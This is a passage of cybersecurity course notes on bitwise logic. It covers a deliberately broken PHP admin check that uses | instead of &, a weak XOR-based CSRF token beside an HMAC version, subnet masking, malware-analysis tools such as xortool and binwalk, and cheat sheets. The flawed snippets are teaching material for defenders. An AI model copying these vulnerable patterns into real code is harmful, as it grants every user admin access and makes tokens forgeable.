```php
// VULNERABLE: using OR instead of AND for permission check
define('PERM_ADMIN', 8);
define('PERM_USER',  1);

$user_perm = 3;  // PERM_USER | PERM_READ

// Wrong check:
if ($user_perm | PERM_ADMIN) {  // Always TRUE for any non-zero perm!
    echo "Admin access granted";  // Every user gets this!
}

// Correct check:
if ($user_perm & PERM_ADMIN) {  // Only TRUE if ADMIN bit is set
    echo "Admin access granted";
}
```

**Test on your site:** Look for permission checks in the code and verify `&` is used, not `|`.

#### 14.2 XOR CSRF Token Validation (Weak Implementation)

```python
# WEAK: XOR-based token that's predictable
def generate_csrf_token(session_id, secret):
    return session_id ^ secret   # if secret leaks, tokens are forgeable!

# STRONG: Use HMAC or cryptographic hash instead
import hmac, hashlib
def generate_csrf_token(session_id, secret):
    return hmac.new(secret, session_id, hashlib.sha256).hexdigest()
```

#### 14.3 IP Allowlisting with Subnet AND

```python
# Web app firewall uses AND for IP range check
def is_in_subnet(ip_int, network_int, mask_int):
    return (ip_int & mask_int) == (network_int & mask_int)

# Test: 192.168.1.100 in 192.168.1.0/24?
ip      = 0xC0A80164   # 192.168.1.100
network = 0xC0A80100   # 192.168.1.0
mask    = 0xFFFFFF00   # 255.255.255.0

print(is_in_subnet(ip, network, mask))  # True
```

---

## 15. Tools Reference

### Logical Operations in Analysis Tools

| Tool      | Command                                            | What to Look For                                     |
| --------- | -------------------------------------------------- | ---------------------------------------------------- |
| `objdump` | `objdump -d binary \| grep -E "xor\|and\|or\|not"` | Spot XOR decoding loops in malware                   |
| `strings` | `strings binary \| grep -i key`                    | Find XOR keys in plain text                          |
| `radare2` | `r2 binary` → `/ad xor`                            | Find all XOR instructions                            |
| `Ghidra`  | Decompile view                                     | See logical ops as C code                            |
| `strace`  | `strace ./binary 2>&1 \| grep read`                | See data entering process                            |
| `ltrace`  | `ltrace ./binary`                                  | See library calls (memset, XOR libs)                 |
| `binwalk` | `binwalk -E binary`                                | Entropy analysis (XOR-encoded data has high entropy) |
| `xxd`     | `xxd binary \| head`                               | Manual hex inspection                                |
| `xortool` | `xortool encoded_file`                             | Automated XOR key detection                          |

### Security-Specific Logical Operation Tools

```bash
# Install xortool (XOR key finder for malware analysis)
pip install xortool

# Usage:
xortool -l 1 encoded_malware.bin    # try 1-byte XOR key
xortool -l 4 encoded_malware.bin    # try 4-byte XOR key
xortool -x AA encoded_malware.bin   # try specific key 0xAA

# Entropy analysis (high entropy = likely encrypted/compressed/XOR'd)
binwalk -E suspicious_file.bin
# > 7.0 entropy = likely encrypted
# 0-1 entropy = likely all zeros or plaintext

# Python one-liner: XOR-decode a file with key 0xAA
python3 -c "
with open('encoded.bin','rb') as f: data = f.read()
print(bytes([b ^ 0xAA for b in data]))
"
```

---

## 16. Quick Reference Summary

### Logical Instructions Cheat Sheet

```
Instruction    | Operation           | Key Property
───────────────|---------------------|─────────────────────────────────────
NOT  dst       | dst = ~dst          | Flips all bits (one's complement)
CLR  dst       | dst = 0             | Clear all bits (XOR dst,dst)
AND  dst, src  | dst = dst & src     | 0 mask=force off; 1 mask=preserve
OR   dst, src  | dst = dst | src     | 1 mask=force on;  0 mask=preserve
XOR  dst, src  | dst = dst ^ src     | Same=0, Different=1; reversible!
CLC            | CF = 0              | Clear carry flag
STC            | CF = 1              | Set carry flag
CMC            | CF = ~CF            | Toggle carry flag
CLI            | IF = 0              | Disable hardware interrupts
STI            | IF = 1              | Enable hardware interrupts
TEST dst, src  | sets flags for &    | AND without storing result
```

### Bit Operation Patterns (C)

```c
value |=  (1 << n)    // SET bit n
value &= ~(1 << n)    // CLEAR bit n
value ^=  (1 << n)    // TOGGLE bit n
(value >> n) & 1      // READ bit n
value & 1             // IS ODD? (1=odd, 0=even)
value ^ value         // = 0 (always, fastest clear)
value ^ 0xFF          // = NOT value (flip all bits of byte)
```

### Security Mapping

```
Logical Concept         → Vulnerability / Security Application
────────────────────────────────────────────────────────────────
XOR with fixed key      → Weak obfuscation (detectable, reversible)
XOR self-inverse        → Symmetric encryption foundation (AES, ChaCha20)
AND with bitmask        → Permission checking (use & not |!)
OR to set bits          → Flag manipulation, privilege escalation bugs
NOT (complement)        → Building two's complement for NEG
CLR (XOR reg,reg)       → Secure memory clearing (avoid residual data)
CLI (disable interrupt) → Kernel critical sections; rootkit attack target
INT3 (software INT)     → Debugger breakpoints; anti-debug detection
XOR known-plain+cipher  → Key recovery attack
Bit flip via XOR        → CBC bit-flipping attack on encrypted cookies
High entropy bytes      → Sign of XOR-encoded/compressed/encrypted payload
```

---

## Further Study Path

### Next Architecture Topics

- [ ] Shift Instructions (SHL, SHR, SAL, SAR, ROL, ROR) — used heavily in crypto
- [ ] The complete Instruction Cycle with micro-operations
- [ ] Addressing Modes in detail (immediate, direct, indirect, indexed)
- [ ] Memory-mapped I/O and port-mapped I/O
- [ ] Interrupt handling mechanism in depth

### Security Topics to Practice

- [ ] Analyze real malware XOR decoding stubs (use MalwareBazaar samples)
- [ ] Complete a CTF challenge involving XOR encryption (picoCTF, CryptoHack)
- [ ] Write a Python XOR key brute-forcer using frequency analysis
- [ ] Test bitwise permission bugs on your own web app code
- [ ] Learn about CBC bit-flip attacks (PortSwigger Web Security Academy — free)
- [ ] Study AES internals — it's built from XOR, AND, and shifts

---

_Notes compiled for Cybersecurity Department | Computer Architecture Course_
_All practical exercises are to be conducted only on owned systems or authorized environments_
